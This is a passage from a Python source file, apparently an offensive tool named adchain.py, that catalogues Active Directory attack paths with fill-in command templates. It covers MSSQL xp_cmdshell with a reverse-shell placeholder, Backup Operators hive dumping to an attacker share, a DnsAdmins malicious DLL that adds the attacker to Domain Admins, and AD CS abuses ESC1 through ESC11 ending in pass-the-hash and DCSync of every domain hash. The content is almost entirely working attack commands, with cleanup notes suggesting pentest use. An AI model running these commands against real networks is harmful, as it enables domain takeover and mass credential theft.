             "xp_cmdshell powershell -e <BASE64_REVSHELL>"),
            ('coerce-relay', 'ALT: coerce the SQL service account to auth to you (relay/crack)',
             "# inside mssqlclient:\n"
             "xp_dirtree \\\\<YOUR_IP>\\share\n"
             "# catch with ntlmrelayx (see NTLMRelay) or impacket-smbserver + hashcat -m 5600"),
            ('cleanup', 'CLEANUP: disable xp_cmdshell again if you enabled it',
             "# inside mssqlclient (only if enable_xp_cmdshell changed server config):\n"
             "disable_xp_cmdshell\n"
             "# or raw SQL: EXEC sp_configure 'xp_cmdshell',0; RECONFIGURE;\n"
             "# xp_dirtree / impersonation change nothing persistent - no revert needed there."),
        ],
    },
    followup=['xp_cmdshell runs as the SQL service account. If it has SeImpersonate, that is a '
              'local-privesc step (Potato family) -> see your local-privesc notes, not this tool.'],
    notes=['-windows-auth = domain creds; drop it for SQL auth (sa:password --local-auth style).',
           'If 1433 is only internal, pivot first: chisel or ssh -L 1433:MSSQL_HOST:1433.'],
)

A('BackupOperators',
    severity='HIGH', category='Privileged group',
    description='Your principal is in Backup Operators (or holds SeBackupPrivilege). Back up the '
                'SAM+SYSTEM hives (or NTDS.dit on a DC) and dump hashes offline - no admin needed.',
    where_to_find=['BloodHound: member of "Backup Operators" (domain OR local on a host).',
                   'whoami /priv on a shell shows SeBackupPrivilege / SeRestorePrivilege.'],
    inputs_needed={'--extra': 'host=<TARGET_HOST>'},
    target_format={'Computer': 'The host you can back up (member server or DC)'},
    commands={
        'Computer': [
            ('remote-reg', 'Remotely save SAM+SYSTEM via reg.py (local admin hashes)',
             "mkdir loot\n"
             "sudo impacket-smbserver share ./loot -smb2support\n"
             "impacket-reg '{domain}/{attacker}:{password}'@{t_sam} save -keyName 'HKLM\\SAM' -o '\\\\<YOUR_IP>\\share'\n"
             "impacket-reg '{domain}/{attacker}:{password}'@{t_sam} save -keyName 'HKLM\\SYSTEM' -o '\\\\<YOUR_IP>\\share'"),
            ('dump-sam', 'Dump the saved hives offline',
             "impacket-secretsdump -sam loot/SAM.save -system loot/SYSTEM.save LOCAL"),
            ('on-dc-ntds', 'On a DC instead: back up NTDS.dit (full domain) - diskshadow/robocopy',
             "# from a shell on the DC with SeBackupPrivilege:\n"
             "# use diskshadow to snapshot C:, robocopy /b the NTDS.dit + SYSTEM hive out, then:\n"
             "impacket-secretsdump -ntds ntds.dit -system SYSTEM.save LOCAL"),
        ],
    },
    followup=['SAM/SYSTEM -> local Administrator hash -> PtH. NTDS.dit -> every domain hash.'],
    notes=['Backup Operators can log on and back up files they normally cannot read - that is the abuse.',
           'No AD objects are changed - but you DO write hive/NTDS copies to a share. CLEANUP: delete the loot '
           '(rm -rf ./loot) and any copies you left on the target (e.g. the diskshadow snapshot / robocopy output).',
           'reg.py needs an SMB share to write the hive copies to (impacket-smbserver above).'],
)

A('DnsAdmins',
    severity='HIGH', category='Privileged group',
    description='Member of DnsAdmins can make the DNS service (runs as SYSTEM on the DC) load an '
                'arbitrary DLL -> code execution as SYSTEM on the Domain Controller.',
    where_to_find=['BloodHound: member of "DnsAdmins".',
                   'nxc ldap {dc_ip} -u <u> -p <p> -M group-mem -o GROUP="DnsAdmins"'],
    inputs_needed={'--extra': 'dll_path=<UNC to your DLL>'},
    target_format={'any': 'The DC running the DNS service'},
    commands={
        'any': [
            ('build-dll', 'Build a DLL that runs your command (host it on a share)',
             "msfvenom -p windows/x64/exec CMD='net group \"Domain Admins\" {attacker} /add /domain' -f dll -o adduser.dll\n"
             "sudo impacket-smbserver share ./ -smb2support"),
            ('set-plugin', 'Point the DNS service at your DLL (needs DnsAdmins)',
             "# from a shell as the DnsAdmins member, OR remotely via dnscmd:\n"
             "dnscmd <DC_HOSTNAME> /config /serverlevelplugindll \\\\<YOUR_IP>\\share\\adduser.dll"),
            ('restart-dns', 'Restart the DNS service to load the DLL (as SYSTEM)',
             "sc.exe \\\\<DC_HOSTNAME> stop dns\n"
             "sc.exe \\\\<DC_HOSTNAME> start dns\n"
             "# your DLL now ran as SYSTEM on the DC"),
            ('cleanup', 'Remove the plugin registration afterwards',
             "reg delete \\\\<DC_HOSTNAME>\\HKLM\\SYSTEM\\CurrentControlSet\\Services\\DNS\\Parameters /v ServerLevelPluginDll /f\n"
             "sc.exe \\\\<DC_HOSTNAME> start dns"),
        ],
    },
    followup=['DLL runs as SYSTEM on the DC -> you own the domain. Added yourself to DA? re-login for the token.'],
    notes=['The DNS service must be restarted for the DLL to load - you need rights to restart it (DnsAdmins grants this on the DC).',
           'dnscmd / sc.exe are Windows tools - run them from a Windows foothold or via RSAT. msfvenom is default Kali.',
           'CLEANUP (MANDATORY): remove ServerLevelPluginDll (last Option) - leaving it breaks DNS if the DLL is gone, '
           'and delete any user you added to Domain Admins.'],
)


# -------------------- CATEGORY 6: AD CS (certipy) ---------------------

A('ESC1',
    severity='CRITICAL', category='AD CS',
    description='Template allows ENROLLEE_SUPPLIES_SUBJECT - request cert as any user.',
    where_to_find=[
        'certipy-ad find -u <you>@<domain> -p <pass> -dc-ip <DC> -ns <DC> -vulnerable -enabled',
        'TO SEE ADCS IN BLOODHOUND: certipy-ad creates a .zip you import into BloodHound CE:',
        '  certipy-ad find -u <you>@<domain> -p <pass> -dc-ip <DC> -ns <DC> -old-bloodhound',
        '  # → creates <timestamp>_Certipy.zip → import into BH CE: Upload Data button → select the .zip',
        '  # Then BH shows ADCS nodes (CAs, templates) and edges (ADCSESC1, ADCSESC2, etc.)',
    ],
    inputs_needed={'--extra': 'template=<name>  ca=<CA>'},
    target_format={'CertTemplate': 'Template name (the cn of the template, e.g. SubCA or UserAuth). '
                                   'NOT a DN. Pass the CA via --extra ca=<CA>, template via --extra template=<name>.'},
    examples=[
        "python3 adchain.py lookup ESC1 -s jackie -t UserAuth --target-type CertTemplate -d SUB.POSEIDON.YZX --dc-ip 192.168.112.162 -p 'Pwned123!' --extra template=UserAuth --extra ca=SUB-DC02-CA",
    ],
    commands={
        'CertTemplate': [
            ('find', 'Find vulnerable templates',
             "certipy-ad find -u {attacker}@{domain} -p '{password}' -dc-ip {dc_ip} -ns {dc_ip} -vulnerable -enabled"),
            ('request', 'Request cert as Administrator (add -sid for strong-mapping DCs)',
             "certipy-ad req -u {attacker}@{domain} -p '{password}' -dc-ip {dc_ip} -ns {dc_ip} -target {dc_ip} -ca '{ca}' -template '{template}' -upn Administrator@{domain} -sid '<ADMIN_SID>'"),
            ('get-sid', 'Get the target SID first (needed by -sid above)',
             "certipy-ad find -u {attacker}@{domain} -p '{password}' -dc-ip {dc_ip} -ns {dc_ip} -vulnerable -stdout | grep -i administrator\n"
             "# OR via LDAP:\n"
             "nxc ldap {dc_ip} -u {attacker} -p '{password}' --query '(sAMAccountName=Administrator)' --attributes objectSid"),
            ('auth', 'Auth with cert -> TGT + NT hash (certipy PRINTS the hash here)',
             "certipy-ad auth -pfx administrator.pfx -dc-ip {dc_ip} -ns {dc_ip}\n"
             "# certipy prints:  [*] Got hash for 'administrator@{domain}': aad3b435b51404eeaad3b435b51404ee:<ADMIN_NT_HASH>\n"
             "# <ADMIN_NT_HASH> = the 32-hex NT after the colon. It also writes administrator.ccache (Kerberos path)."),
            ('pth', 'FOLLOW-UP: PtH as Administrator with that hash',
             "impacket-wmiexec -hashes ':<ADMIN_NT_HASH>' '{domain}/Administrator@{dc_ip}'"),
            ('dcsync', 'FOLLOW-UP: Administrator is DA -> DCSync every hash (krbtgt -> Golden Ticket)',
             "impacket-secretsdump '{domain}/Administrator@{dc_ip}' -hashes ':<ADMIN_NT_HASH>' -just-dc -outputfile /tmp/ntds\n"
             "# ALT (Kerberos, no hash): export KRB5CCNAME=$(pwd)/administrator.ccache ; impacket-secretsdump -k -no-pass {domain}/Administrator@{dc_fqdn} -just-dc"),
        ],
    },
    followup=['Admin TGT + NT hash in one shot.'],
    notes=['Template must have: Client Auth EKU + Enrollee Supplies Subject + any user enroll.',
           '-sid is REQUIRED on DCs with strong certificate mapping enforced (KB5014754, Full Enforcement since Feb 2025). '
           'Without it auth fails with KDC_ERR_CERTIFICATE_MISMATCH. Certipy v4.8+/v5 supports -sid.',
           'Get <ADMIN_SID> from BloodHound (node info) or: nxc ldap {dc_ip} -u <u> -p <p> '
           '--query "(sAMAccountName=Administrator)" --attributes objectSid',
           'If the request errors on LDADPS/channel-binding, add -ldap-scheme ldap (forces plain LDAP), '
           'as in: certipy-ad req ... -ldap-scheme ldap'],
)

A('ESC2',
    severity='CRITICAL', category='AD CS',
    description='Template with "Any Purpose" EKU or no EKU restrictions.',
    where_to_find=['certipy-ad find -vulnerable.'],
    inputs_needed={'--extra': 'template=<name>  ca=<CA>'},
    target_format={'CertTemplate': 'Template name'},
    commands={
        'CertTemplate': [
            ('exploit', 'Same methodology as ESC1 (add -sid on strong-mapping DCs)',
             "certipy-ad req -u {attacker}@{domain} -p '{password}' -dc-ip {dc_ip} -ns {dc_ip} -target {dc_ip} -ca '{ca}' -template '{template}' -upn Administrator@{domain} -sid '<ADMIN_SID>'"),
            ('auth', 'Auth -> TGT + NT hash (certipy PRINTS the hash here)',
             "certipy-ad auth -pfx administrator.pfx -dc-ip {dc_ip} -ns {dc_ip}\n"
             "# certipy prints:  aad3b435b51404eeaad3b435b51404ee:<ADMIN_NT_HASH>  -> <ADMIN_NT_HASH> is the 32-hex NT after the colon."),
            ('pth', 'FOLLOW-UP: PtH as Administrator with that hash',
             "impacket-wmiexec -hashes ':<ADMIN_NT_HASH>' '{domain}/Administrator@{dc_ip}'"),
            ('dcsync', 'FOLLOW-UP: Administrator is DA -> DCSync every hash (krbtgt -> Golden Ticket)',
             "impacket-secretsdump '{domain}/Administrator@{dc_ip}' -hashes ':<ADMIN_NT_HASH>' -just-dc -outputfile /tmp/ntds"),
        ],
    },
    followup=['Same as ESC1 — Administrator TGT + NT hash in one shot.'],
    notes=['See ESC1 note on -sid (KB5014754 strong-mapping enforcement).',
           'If certipy-ad req fails with LDAPS/channel-binding errors: add -ldap-scheme ldap.'],
)

A('ESC3',
    severity='CRITICAL', category='AD CS',
    description='Enrollment Agent template -> request cert on-behalf-of any user.',
    where_to_find=['certipy-ad find -vulnerable.'],
    inputs_needed={'--extra': 'agent-template=<name>  target-template=User  ca=<CA>'},
    target_format={'CertTemplate': 'Agent template'},
    commands={
        'CertTemplate': [
            ('request-agent', 'Request enrollment agent cert',
             "certipy-ad req -u {attacker}@{domain} -p '{password}' -dc-ip {dc_ip} -ns {dc_ip} -ca '{ca}' -template '{template}'"),
            ('on-behalf', 'Request Admin cert on-behalf-of',
             "certipy-ad req -u {attacker}@{domain} -p '{password}' -dc-ip {dc_ip} -ns {dc_ip} -ca '{ca}' -template User -on-behalf-of '{domain}\\Administrator' -pfx {attacker}.pfx"),
            ('auth', 'Auth as Admin (-ns = DC nameserver, avoids DNS timeout over VPN). PRINTS the NT hash.',
             "certipy-ad auth -pfx administrator.pfx -dc-ip {dc_ip} -ns {dc_ip}\n"
             "# certipy prints:  aad3b435b51404eeaad3b435b51404ee:<ADMIN_NT_HASH>  (+ administrator.ccache)"),
            ('pth', 'FOLLOW-UP: PtH as Administrator with that hash',
             "impacket-wmiexec -hashes ':<ADMIN_NT_HASH>' '{domain}/Administrator@{dc_ip}'"),
            ('dcsync', 'FOLLOW-UP: Administrator is DA -> DCSync every hash (krbtgt -> Golden Ticket)',
             "impacket-secretsdump '{domain}/Administrator@{dc_ip}' -hashes ':<ADMIN_NT_HASH>' -just-dc -outputfile /tmp/ntds"),
        ],
    },
    followup=['Administrator TGT + NT hash -> PtH / DCSync (last two Options).'],
    notes=['Read-only on templates (no DACL change) - no cleanup. The on-behalf request leaves an issued cert in the CA log.',
           'ca / template names come from: certipy-ad find -vulnerable -stdout (or BloodHound AD CS nodes).'],
)

A('ESC4',
    severity='CRITICAL', category='AD CS',
    description='Template DACL writable -> modify to ESC1-vulnerable, exploit, restore.',
    where_to_find=[
        'certipy-ad find -vulnerable -stdout : ESC4 = a template where your SID has Write/WriteDacl/WriteOwner.',
        'BloodHound: GenericAll/GenericWrite/WriteDacl edge onto a Certificate Template (pki template) node.',
        'template / ca names come straight from the certipy find output.',
    ],
    inputs_needed={'--extra': 'template=<name>  ca=<CA>'},
    target_format={'CertTemplate': 'Template'},
    commands={
        'CertTemplate': [
            ('save', 'STEP 1: Save original config to JSON (certipy-ad v5: -save-configuration) - MANDATORY for restore',
             "certipy-ad template -u {attacker}@{domain} -p '{password}' -dc-ip {dc_ip} -ns {dc_ip} -template '{template}' -save-configuration {template}_orig.json"),
            ('make-vuln', 'STEP 2: Make vulnerable (ESC1-style: pushes ENROLLEE_SUPPLIES_SUBJECT + Client Auth EKU)',
             "certipy-ad template -u {attacker}@{domain} -p '{password}' -dc-ip {dc_ip} -ns {dc_ip} -template '{template}' -write-default-configuration"),
            ('exploit', 'STEP 3: Now exploit as ESC1 (-> administrator.pfx)',
             "# <ADMIN_SID> = Administrator objectSid. Get it first:\n"
             "#   nxc ldap {dc_ip} -u {attacker} -p '{password}' --query '(sAMAccountName=Administrator)' --attributes objectSid\n"
             "certipy-ad req -u {attacker}@{domain} -p '{password}' -dc-ip {dc_ip} -ns {dc_ip} -target {dc_ip} -ca '{ca}' -template '{template}' -upn Administrator@{domain} -sid '<ADMIN_SID>'"),
            ('auth', 'STEP 4: Auth with the pfx -> TGT + NT hash (safe to run before OR after restore; the pfx is offline)',
             "certipy-ad auth -pfx administrator.pfx -dc-ip {dc_ip} -ns {dc_ip}\n"
             "# certipy prints:  aad3b435b51404eeaad3b435b51404ee:<ADMIN_NT_HASH>"),
            ('pth-dcsync', 'STEP 5: PtH + DCSync as Administrator (DA) with that hash',
             "impacket-wmiexec -hashes ':<ADMIN_NT_HASH>' '{domain}/Administrator@{dc_ip}'\n"
             "impacket-secretsdump '{domain}/Administrator@{dc_ip}' -hashes ':<ADMIN_NT_HASH>' -just-dc -outputfile /tmp/ntds"),
            ('restore', 'CLEANUP (CRITICAL): restore the saved template config - you MUTATED a live template',
             "certipy-ad template -u {attacker}@{domain} -p '{password}' -dc-ip {dc_ip} -ns {dc_ip} -template '{template}' -write-configuration {template}_orig.json\n"
             "# verify it matches the original: certipy-ad template ... -template '{template}' -save-configuration {template}_check.json ; diff {template}_orig.json {template}_check.json"),
        ],
    },
    followup=['Same as ESC1.'],
    notes=['ALWAYS restore template to original state (last Option) - you temporarily made a real template ESC1-vulnerable.',
           'Save the config BEFORE modifying (Step 1) - without the JSON backup you cannot cleanly restore.'],
)

A('ESC6',
    severity='CRITICAL', category='AD CS',
    description='CA has EDITF_ATTRIBUTESUBJECTALTNAME2 -> ANY template allows SAN.',
    where_to_find=['certipy-ad find -vulnerable.'],
    inputs_needed={'--extra': 'ca=<CA>'},
    target_format={'CA': 'CA name'},
    commands={
        'CA': [
            ('exploit', 'Request with SAN=Administrator (add -sid on strong-mapping DCs)',
             "# <ADMIN_SID> = Administrator objectSid. Get it first:\n"
             "#   nxc ldap {dc_ip} -u {attacker} -p '{password}' --query '(sAMAccountName=Administrator)' --attributes objectSid\n"
             "certipy-ad req -u {attacker}@{domain} -p '{password}' -dc-ip {dc_ip} -ns {dc_ip} -ca '{ca}' -template User -upn Administrator@{domain} -sid '<ADMIN_SID>'"),
            ('auth', 'Auth -> TGT + NT hash (certipy PRINTS the hash here)',
             "certipy-ad auth -pfx administrator.pfx -dc-ip {dc_ip} -ns {dc_ip}\n"
             "# certipy prints:  aad3b435b51404eeaad3b435b51404ee:<ADMIN_NT_HASH>  -> the 32-hex NT after the colon."),
            ('pth', 'FOLLOW-UP: PtH as Administrator with that hash',
             "impacket-wmiexec -hashes ':<ADMIN_NT_HASH>' '{domain}/Administrator@{dc_ip}'"),
            ('dcsync', 'FOLLOW-UP: Administrator is DA -> DCSync every hash (krbtgt -> Golden Ticket)',
             "impacket-secretsdump '{domain}/Administrator@{dc_ip}' -hashes ':<ADMIN_NT_HASH>' -just-dc -outputfile /tmp/ntds"),
        ],
    },
    followup=['Same as ESC1 — Administrator TGT + NT hash.'],
    notes=['CVE-2022-26923 patched. Many unpatched CAs remain.',
           'See ESC1 note on -sid (KB5014754 strong-mapping enforcement).',
           'If certipy-ad req fails with LDAPS/channel-binding errors: add -ldap-scheme ldap.'],
)

A('ESC7',
    severity='CRITICAL', category='AD CS',
    description='CA DACL abuse - you have Manage CA or Issue Certificates rights.',
    where_to_find=['certipy-ad find -vulnerable (ESC7 at CA level).'],
    inputs_needed={'--extra': 'ca=<CA>'},
    target_format={'CA': 'CA name'},
    commands={
        'CA': [
            ('officer', 'Grant yourself CA Officer',
             "certipy-ad ca -u {attacker}@{domain} -p '{password}' -dc-ip {dc_ip} -ns {dc_ip} -ca '{ca}' -add-officer {attacker}"),
            ('request', 'Submit (will be denied) - note the Request ID it prints',
             "# <ADMIN_SID> = Administrator objectSid: nxc ldap {dc_ip} -u {attacker} -p '{password}' --query '(sAMAccountName=Administrator)' --attributes objectSid\n"
             "certipy-ad req -u {attacker}@{domain} -p '{password}' -dc-ip {dc_ip} -ns {dc_ip} -ca '{ca}' -template SubCA -upn Administrator@{domain} -sid '<ADMIN_SID>'\n"
             "# output on denial:  [-] Request ID is <REQ_ID>  (or 'Would you like to save the private key? ...' -> save it).\n"
             "#   <REQ_ID> is that number - feed it to -issue-request / -retrieve below."),
            ('issue', 'Issue the denied request (<REQ_ID> = the number printed above)',
             "certipy-ad ca -u {attacker}@{domain} -p '{password}' -dc-ip {dc_ip} -ns {dc_ip} -ca '{ca}' -issue-request <REQ_ID>"),
            ('retrieve', 'Retrieve the now-issued cert -> administrator.pfx (same <REQ_ID>)',
             "certipy-ad req -u {attacker}@{domain} -p '{password}' -dc-ip {dc_ip} -ns {dc_ip} -ca '{ca}' -retrieve <REQ_ID>"),
            ('auth', 'Auth (-ns = DC nameserver, avoids DNS timeout over VPN). PRINTS the NT hash.',
             "certipy-ad auth -pfx administrator.pfx -dc-ip {dc_ip} -ns {dc_ip}\n"
             "# certipy prints:  aad3b435b51404eeaad3b435b51404ee:<ADMIN_NT_HASH>"),
            ('pth-dcsync', 'FOLLOW-UP: PtH + DCSync as Administrator (DA) with that hash',
             "impacket-wmiexec -hashes ':<ADMIN_NT_HASH>' '{domain}/Administrator@{dc_ip}'\n"
             "impacket-secretsdump '{domain}/Administrator@{dc_ip}' -hashes ':<ADMIN_NT_HASH>' -just-dc -outputfile /tmp/ntds"),
            ('cleanup', 'CLEANUP: remove the CA Officer right you granted yourself',
             "certipy-ad ca -u {attacker}@{domain} -p '{password}' -dc-ip {dc_ip} -ns {dc_ip} -ca '{ca}' -remove-officer {attacker}\n"
             "# the issued SubCA cert stays in the CA database - note the REQ_ID in your report"),
        ],
    },
    followup=['Same as ESC1.'],
    notes=['MUTATES the CA: you add yourself as an officer (and enable/issue a SubCA request). '
           'Remove the officer right afterwards (last Option) and document the issued cert.',
           'ca name from: certipy-ad find -vulnerable -stdout.'],
)

A('ESC8',
    severity='CRITICAL', category='AD CS / NTLM relay',
    description='AD CS web enrollment with NTLM -> relay machine account for cert.',
    where_to_find=['certipy-ad find -oid shows HTTP endpoints. curl /certsrv returns 401 NTLM.'],
    inputs_needed={'--extra': 'ca=<CA_FQDN>  coerce-target=<DC_FQDN>  template=DomainController'},
    target_format={'CA': 'CA FQDN'},
    commands={
        'CA': [
            ('relay', 'Start ntlmrelayx targeting AD CS web',
             "sudo impacket-ntlmrelayx -t http://{ca}/certsrv/certfnsh.asp --adcs --template '{template}' -smb2support"),
            ('coerce', 'Coerce the DC to auth to your relay (terminal 2)',
             INSTALL['PetitPotam'] + "\n"
             "# <KALI_FQDN> must RESOLVE to you - add a DNS record first if needed (see AddDnsRecord)\n"
             "python3 PetitPotam.py -u {attacker} -p '{password}' -d {domain} <KALI_FQDN> {dc_ip}\n"
             "# ALT coercions if PetitPotam is patched: DFSCoerce / PrinterBug / Coercer / nxc -M coerce_plus"),
            ('save-cert', 'Base64 cert in relay output',
             "echo '<B64>' | base64 -d > dc01.pfx"),
            ('auth', 'Auth as DC01$',
             "certipy-ad auth -pfx dc01.pfx -dc-ip {dc_ip} -ns {dc_ip}"),
            ('dcsync', 'DCSync with DC01$ ticket',
             "export KRB5CCNAME=dc01.ccache\nimpacket-secretsdump -k -no-pass {domain}/dc01\\$@<DC_FQDN>"),
        ],
    },
    followup=['krbtgt hash -> Golden Ticket.'],
    notes=['Need DNS record for KALI_FQDN. See AddDnsRecord attack.'],
)

A('ESC9',
    severity='HIGH', category='AD CS',
    description='No security extension on cert - weak mapping, impersonate via UPN change.',
    where_to_find=['certipy-ad find -vulnerable (ESC9 flag).'],
    inputs_needed={'--extra': 'template=<name>  ca=<CA>  victim=<USER_WITH_WRITE>'},
    target_format={'CertTemplate': 'Template'},
    commands={
        'CertTemplate': [
            ('change-upn', 'Need GenericWrite on <VICTIM> to change their UPN',
             "# <VICTIM> = an account you have GenericWrite on (BH: GenericWrite edge to a User you control).\n"
             "# RECORD the victim's ORIGINAL userPrincipalName first (for the restore step):\n"
             "nxc ldap {dc_ip} -u {attacker} -p '{password}' --query '(sAMAccountName=<VICTIM>)' --attributes userPrincipalName\n"
             "certipy-ad account -u {attacker}@{domain} -p '{password}' -dc-ip {dc_ip} -ns {dc_ip} -user <VICTIM> -upn Administrator update"),
            ('request', 'Request cert as victim',
             "certipy-ad req -u <VICTIM>@{domain} -p '<VICTIM_PASS>' -dc-ip {dc_ip} -ns {dc_ip} -ca '{ca}' -template '{template}'"),
            ('restore', 'CLEANUP: restore victim UPN (MUST revert - you changed it)',
             "certipy-ad account -u {attacker}@{domain} -p '{password}' -dc-ip {dc_ip} -ns {dc_ip} -user <VICTIM> -upn '<ORIGINAL_UPN>' update"),
            ('auth', 'Auth - maps to Administrator (PRINTS Administrator NT hash)',
             "certipy-ad auth -pfx <VICTIM>.pfx -domain {domain} -dc-ip {dc_ip} -ns {dc_ip}\n"
             "# certipy prints:  aad3b435b51404eeaad3b435b51404ee:<ADMIN_NT_HASH>  (the hash is Administrator's, not the victim's)"),
            ('pth-dcsync', 'FOLLOW-UP: PtH + DCSync as Administrator (DA) with that hash',
             "impacket-wmiexec -hashes ':<ADMIN_NT_HASH>' '{domain}/Administrator@{dc_ip}'\n"
             "impacket-secretsdump '{domain}/Administrator@{dc_ip}' -hashes ':<ADMIN_NT_HASH>' -just-dc -outputfile /tmp/ntds"),
        ],
    },
    followup=['Same as ESC1.'],
    notes=['<VICTIM_PASS>: if you only have GenericWrite (not the password), reset it first via ForceChangePassword/shadow-cred, '
           'or use -H <victim_nt> instead of -p on the request step.',
           'MUTATES the victim: you temporarily set its UPN to Administrator. '
           'Record the original UPN BEFORE the swap and restore it (the restore Option).',
           'ca / template from: certipy-ad find -vulnerable -stdout (ESC9 flag).'],
)

A('ESC10',
    severity='HIGH', category='AD CS',
    description='Weak cert mapping on DC - StrongCertificateBindingEnforcement != 2.',
    where_to_find=['certipy-ad find -oid.'],
    inputs_needed={'standard': 'Same as ESC9.'},
    target_format={'CertTemplate': 'Template'},
    commands={
        'CertTemplate': [
            ('detect', 'Confirm StrongCertificateBindingEnforcement is NOT 2 on the DC',
             "nxc ldap {dc_ip} -u {attacker} -p '{password}' --query '(objectClass=computer)' --attributes operatingSystem\n"
             "# Check registry (from a shell on the DC or via nxc -x):\n"
             "# reg query 'HKLM\\SYSTEM\\CurrentControlSet\\Services\\Kdc' /v StrongCertificateBindingEnforcement\n"
             "# Value 0 or 1 = vulnerable; 2 = not vulnerable (Full Enforcement)"),
            ('change-upn', 'STEP 1: change victim UPN to Administrator (need GenericWrite on victim)',
             "# RECORD original UPN first:\n"
             "nxc ldap {dc_ip} -u {attacker} -p '{password}' --query '(sAMAccountName=<VICTIM>)' --attributes userPrincipalName\n"
             "certipy-ad account -u {attacker}@{domain} -p '{password}' -dc-ip {dc_ip} -ns {dc_ip} -user <VICTIM> -upn Administrator@{domain} update"),
            ('request', 'STEP 2: Request cert as victim (cert maps by UPN)',
             "certipy-ad req -u <VICTIM>@{domain} -p '<VICTIM_PASS>' -dc-ip {dc_ip} -ns {dc_ip} -ca '{ca}' -template '{template}'"),
            ('restore', 'STEP 3: CLEANUP - restore victim UPN (MUST revert)',
             "certipy-ad account -u {attacker}@{domain} -p '{password}' -dc-ip {dc_ip} -ns {dc_ip} -user <VICTIM> -upn '<ORIGINAL_UPN>' update"),
            ('auth', 'STEP 4: Auth with cert -> maps to Administrator (PRINTS Administrator NT hash)',
             "certipy-ad auth -pfx <VICTIM>.pfx -domain {domain} -dc-ip {dc_ip} -ns {dc_ip}\n"
             "# certipy prints:  aad3b435b51404eeaad3b435b51404ee:<ADMIN_NT_HASH>  -> the 32-hex NT after the colon."),
            ('pth', 'STEP 5: PtH as Administrator with the extracted hash',
             "impacket-wmiexec -hashes ':<ADMIN_NT_HASH>' '{domain}/Administrator@{dc_ip}'"),
            ('dcsync', 'STEP 6: Administrator is DA -> DCSync every hash (krbtgt -> Golden Ticket)',
             "impacket-secretsdump '{domain}/Administrator@{dc_ip}' -hashes ':<ADMIN_NT_HASH>' -just-dc -outputfile /tmp/ntds"),
        ],
    },
    followup=['Same as ESC9 — the weak cert mapping is the enabler.'],
    notes=['ESC10 is ESC9 with a DC-wide weak mapping config instead of a per-template issue.',
           'StrongCertificateBindingEnforcement=2 (Full Enforcement, enforced since Feb 2025 on patched DCs) blocks this.',
           'MUTATES the victim UPN (like ESC9) — record and restore the original UPN (Step 3).'],
)

A('ESC5',
    severity='HIGH', category='AD CS',
    description='PKI object control - you have write/owner on CA host computer obj, CA AD object, or the '
                'Enrollment Services / NTAuthCertificates / Certificate Templates container. Leads to ESC7 or CA takeover.',
    where_to_find=['certipy-ad find -vulnerable -stdout (look for [!] under CA Permissions / Object Control).',
                   'BloodHound: GenericAll/WriteDacl/WriteOwner/Owns edge onto the CA computer or a PKI container object.'],
    inputs_needed={'--extra': 'ca=<CA>  ca_host=<CA_COMPUTER>'},
    target_format={'CA': 'CA name', 'Computer': 'CA host computer (sAMAccountName + $, e.g. DC02$; NOT the DN/FQDN)'},
    commands={
        'CA': [
            ('pivot', 'ESC5 is an access-control precondition, not a one-shot. Convert your write into ESC7:',
             "# 1) you hold write/owner on the CA object or CA host -> grant yourself CA Officer (ESC7 path):\n"
             "certipy-ad ca -u {attacker}@{domain} -p '{password}' -dc-ip {dc_ip} -ns {dc_ip} -ca '{ca}' -add-officer {attacker}\n"
             "# 2) then follow ESC7 (enable SubCA template, issue, retrieve)."),
            ('ca-host-takeover', 'If you control the CA HOST computer account -> dump the CA private key',
             "# with SYSTEM/admin on the CA host:\n"
             "certipy-ad ca -u {attacker}@{domain} -p '{password}' -dc-ip {dc_ip} -ns {dc_ip} -ca '{ca}' -backup\n"
             "# -> yields the CA cert+key; forge any cert offline with:\n"
             "# <ADMIN_SID> = Administrator objectSid: nxc ldap {dc_ip} -u {attacker} -p '{password}' --query '(sAMAccountName=Administrator)' --attributes objectSid\n"
             "certipy-ad forge -ca-pfx '{ca}.pfx' -upn Administrator@{domain} -sid '<ADMIN_SID>'\n"
             "# forge writes administrator.pfx -> auth it like any other ESC to get the hash + ccache:\n"
             "certipy-ad auth -pfx administrator.pfx -dc-ip {dc_ip} -ns {dc_ip}   # prints aad3b435...:<ADMIN_NT_HASH>\n"
             "# then PtH + DCSync as DA:\n"
             "impacket-wmiexec -hashes ':<ADMIN_NT_HASH>' '{domain}/Administrator@{dc_ip}'\n"
             "impacket-secretsdump '{domain}/Administrator@{dc_ip}' -hashes ':<ADMIN_NT_HASH>' -just-dc -outputfile /tmp/ntds"),
        ],
    },
    followup=['ESC5 -> ESC7 (CA Officer) OR ESC5 -> CA key backup -> forge (golden cert).'],
    notes=['ESC5 is broad: any object in the PKI control path (CA computer, CA AD object, PKI containers) counts.',
           'See ESC7 for the officer->issue chain; see GoldenTicket analog for forged-cert persistence.',
           'CLEANUP: if you took the ESC7 pivot (added yourself as CA Officer), remove it afterwards: '
           "certipy-ad ca ... -ca '{ca}' -remove-officer {attacker}. The -backup (CA key export) reads only - no revert, "
           'but a forged "golden cert" is domain-wide persistence: document it (full remediation = rotate the CA key).'],
)

A('ESC11',
    severity='CRITICAL', category='AD CS',
    description='CA RPC enrollment (ICertPassage/ICPR) does NOT enforce encryption '
                '(IF_ENFORCEENCRYPTICERTREQUEST off) -> relay coerced NTLM to the CA RPC interface for a cert.',
    where_to_find=['certipy-ad find -stdout : CA output shows "Enforce Encryption for Requests : Disabled".',
                   'BloodHound-adjacent: any coercible privileged machine (DC) + reachable CA RPC endpoint.'],
    inputs_needed={'--extra': 'ca=<CA>  ca_ip=<CA_IP>  template=DomainController  victim_ip=<DC_IP>  listener_ip=<YOUR_IP>'},
    target_format={'CA': 'CA name'},
    commands={
        'CA': [
            ('detect', 'Confirm encryption not enforced on RPC enrollment',
             "certipy-ad find -u {attacker}@{domain} -p '{password}' -dc-ip {dc_ip} -ns {dc_ip} -stdout | grep -iA2 'Enforce Encryption'"),
            ('relay', 'Start the relay to the CA RPC interface (terminal 1)',
             "certipy-ad relay -target 'rpc://<CA_IP>' -ca '{ca}' -template DomainController"),
            ('coerce', 'Coerce a privileged machine to authenticate to YOUR listener (terminal 2)',
             INSTALL['Coercer'] + "\n"
             "coercer coerce -l <YOUR_IP> -t <DC_IP> -d {domain} -u {attacker} -p '{password}'\n"
             "# alternatives: certipy-ad relay also pairs with PetitPotam / PrinterBug / nxc -M coerce_plus"),
            ('auth', 'Relay yields a machine .pfx (<DC> = the coerced DC short name) -> auth to get hash + ccache',
             "certipy-ad auth -pfx '<DC>.pfx' -dc-ip {dc_ip} -ns {dc_ip}\n"
             "# prints the DC MACHINE account hash  aad3b435...:<DC_MACHINE_NT>  and writes <DC>.ccache"),
